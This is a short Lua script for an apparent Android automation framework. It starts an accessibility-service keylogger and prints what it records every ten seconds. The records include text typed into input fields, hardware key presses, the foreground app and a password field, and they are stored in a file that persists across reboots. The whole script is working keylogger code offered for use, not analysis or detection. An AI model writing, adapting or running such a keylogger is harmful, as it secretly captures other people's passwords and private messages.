-- 按键 / 输入监控脚本（设备端）
-- keylog.start() 后，无障碍服务记录：
--   * 软键盘/输入框文字变化（TYPE_VIEW_TEXT_CHANGED）→ kind="text"
--   * 硬件按键（onKeyEvent）→ kind="key"（需要 flagRequestFilterKeyEvents）
--   * 前台应用切换（TYPE_WINDOW_STATE_CHANGED）→ kind="window"
-- 记录写到 filesDir/keylog.jsonl，重启后仍在；keylog.recent(n) 返回最近 n 条（新的在前）。

local POLL_MS = 2000
local REPORT_EVERY = 10          -- 每 10 秒打印一次新增
local REPORT_COUNT = 20

local function say(s) log(tostring(s)) end

if not keylog then
    say("keylog API 不可用（base 需要 1.6.0+）")
    return
end

say("== keylog monitor start ==")
keylog.clear()
keylog.start()
local st = keylog.status()
say("enabled=" .. tostring(st.enabled) .. " count=" .. tostring(st.count))

local seen = 0
local elapsed = 0
while not hot.isStopped() do
    sleep(POLL_MS)
    elapsed = elapsed + POLL_MS
    if elapsed >= REPORT_EVERY * 1000 then
        elapsed = 0
        local st2 = keylog.status()
        if st2.count > seen then
            local rows = keylog.recent(REPORT_COUNT)
            say(string.format("-- keylog count=%d, recent %d --", st2.count, #rows))
            for i = #rows, 1, -1 do
                local r = rows[i]
                say(string.format("%s | %s | pkg=%s | key=%s | text=%s | pw=%s",
                        os.date("%H:%M:%S", math.floor(r.time / 1000)),
                        tostring(r.kind), tostring(r.pkg), tostring(r.key),
                        tostring(r.text), tostring(r.password)))
            end
            seen = st2.count
        end
    end
end

keylog.stop()
say("== keylog monitor stop ==")
